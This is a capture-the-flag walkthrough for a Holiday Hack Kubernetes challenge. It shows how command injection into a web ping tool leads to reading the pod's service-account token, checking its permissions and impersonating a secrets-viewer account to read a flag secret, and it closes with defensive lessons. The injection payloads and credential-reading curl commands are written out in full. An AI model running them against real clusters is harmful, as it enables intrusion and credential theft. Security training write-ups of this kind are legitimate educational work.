# OBJECTIVE 18 – Kubernetes Introduction #
| | |
|---|---|
| **Difficulty** | ❄️❄️❄️ |
| **Category** | Cloud — Kubernetes / containers |
| **Tools** | Browser, `curl` |
| **Weakness (CWE)** | [CWE-862 — Missing Authorization](https://cwe.mitre.org/data/definitions/862.html) + [CWE-78](https://cwe.mitre.org/data/definitions/78.html) · report finding [**NP-18**](PENTEST-REPORT.md#np-18) |
[Direct Link](https://kubechall-hryddrddhe4sy.gx.holidayhackchallenge.com/)  <!-- instance-specific: use your own -->

## OBJECTIVE : ##
> Morcel Nougat in Constellation Command found a door with a party behind it: a FrostLink satellite pinger. Find out who's invited, and enter the secret you uncover in your badge. The door opens after five completed challenges and a full chat with Morcel.


## HINTS: ##
<details>
  <summary>Hints provided for Objective 18</summary>
>- Once you're inside, look for the credentials the pod itself was given. Ask what that identity can do, and whether it can pretend to be someone with more access.
>- The pinger passes your selection somewhere it probably shouldn't. Try making it run something other than a ping.
</details>

## Attack chain at a glance
```mermaid
flowchart TD
    A["Ping tool: satellite=127.0.0.1 | id<br/>→ command injection in pod"] --> B[Read service-account token]
    B --> C[List secrets → 403 Forbidden]
    C --> D["SelfSubjectRulesReview<br/>→ may 'impersonate' secrets-viewer"]
    D --> E["Re-request with Impersonate-User header<br/>→ read ctf-flag secret"]
    E --> F[base64 decode → flag + admin password]
```
#

## PROCEDURE : ##

First - a quick primer, because this challenge drops you into it with no warning.
 
**Kubernetes** (often shortened to **k8s**) is a system for running applications inside containers across one or many servers. A few terms used below:
 
- **Cluster** — the whole system.
- **Pod** — a running app, wrapped in a container. The web app we attacked lives in a pod.
- **API server** — the "brain" of the cluster. Everything is done by asking it over HTTPS. In our pod it was reachable at `https://10.43.0.1:443`.
- **ServiceAccount** — the *identity* a pod runs as. Every pod is automatically handed a login token so its app can talk to the API server. 
- **Secret** — Kubernetes' built-in place to store passwords and keys. These are only base64-encoded (scrambled, not encrypted), so anyone allowed to read them gets the plain text.
- **RBAC** — "Role-Based Access Control", the permission system that decides what each identity is allowed to do.
 
The short version of the whole challenge: we ran commands inside a pod, borrowed the pod's identity, discovered that identity was allowed to *pretend to be* a more powerful identity, and used that to read a secret.
 
## PROCEDURE : ##
 
The pinger takes an IP address and runs a `ping` on it behind the scenes. By adding `| <command>` to our input, we can run our own commands and see the output. First check who we are:
 
```
satellite=127.0.0.1 | id
```
Result: `uid=1000(appuser) ...` — we have a foothold.
 
Looking at the environment variables tells us that we're inside a Kubernetes pod:
 
```
satellite=127.0.0.1 | env
```
The names `HOSTNAME=webapp-5656c899c5-7v9k7` and `KUBERNETES_SERVICE_HOST=10.43.0.1` tell us this is a pod, and where the cluster's API server lives.
 
Kubernetes drops the pod's login token into a known file. We read it, plus which "namespace" (i.e. "folder") we're in:
 
```
satellite=127.0.0.1 | cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
satellite=127.0.0.1 | cat /var/run/secrets/kubernetes.io/serviceaccount/token
```
We're in namespace `default`, running as an identity called `default`.
 
Using that token, we ask the API server for the list of secrets:
 
```
satellite=127.0.0.1 | curl -sk -H \"Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)\" https://10.43.0.1/api/v1/namespaces/default/secrets
```
Response: `403 Forbidden` — our identity isn't allowed to list secrets. 

Kubernetes will happily tell you your own permissions. We can ask with a "SelfSubjectRulesReview":
 
```
satellite=127.0.0.1 | curl -sk -X POST -H \"Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)\" -H \"Content-Type: application/json\" --data '{\"spec\":{\"namespace\":\"default\"},\"kind\":\"SelfSubjectRulesReview\",\"apiVersion\":\"authorization.k8s.io/v1\"}' https://10.43.0.1/apis/authorization.k8s.io/v1/selfsubjectrulesreviews
```
The interesting line in the reply:
```
"verbs": ["impersonate"], "resources": ["serviceaccounts"], "resourceNames": ["secrets-viewer"]
```
Translation: *we're allowed to pretend to be another identity called `secrets-viewer`* — which, by its name, can clearly read secrets.
 
We keep using our own token, but add an `Impersonate-User` header so the API server treats us as `secrets-viewer`:
 
```
satellite=127.0.0.1 | curl -sk -H \"Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)\" -H \"Impersonate-User: system:serviceaccount:default:secrets-viewer\" https://10.43.0.1/api/v1/namespaces/default/secrets
```
This time it works, returning a secret named `ctf-flag` with two base64 values.
 
Decode the base64 (use [Cyberchef](https://gchq.github.io/CyberChef)):
```
flag            -> HHC{k8s_rbac_misconfiguration_is_dangerous}
admin-password  -> superSecretAdminPassword123!
```
Enter the flag in the badge. Done.
 
### A note on the backslashes
When editing the request in the browser console, the header's double quotes are written as `\"`. This is only to stop JavaScript from breaking the line — the server receives normal `"` quotes.
 
## LESSONS LEARNED : ##
 
The flag spells out the moral: a Kubernetes **RBAC misconfiguration is dangerous**. A few plain takeaways:
 
- **Don't feed user input to a command line.** The whole break-in started with the pinger running our text as a shell command. Inputs should be validated and never pasted into a shell.
- **Every pod carries a login token by default.** The moment an attacker can run commands in a pod, they inherit that pod's cluster identity. Pods that don't need to talk to Kubernetes should have this turned off (`automountServiceAccountToken: false`).
- **"Impersonate" is as good as handing over the keys.** Letting one identity impersonate another gives it that other identity's powers. Here, a weak account could become a secret-reading account. These grants should be rare and carefully reviewed.
- **Kubernetes Secrets are not encrypted by default** — only base64-encoded. The only real protection is making sure the wrong people can't read them, which is exactly what failed here.


 #
[<<< Previous Objective (17 - 3D Printer)](OBJECTIVE%2017%20-%203D%20Printer.md)|.........................................................| [Next Objective (19 - Prishing) >>>](OBJECTIVE%2019%20-%20Prishing.md)|
:-|--|-:
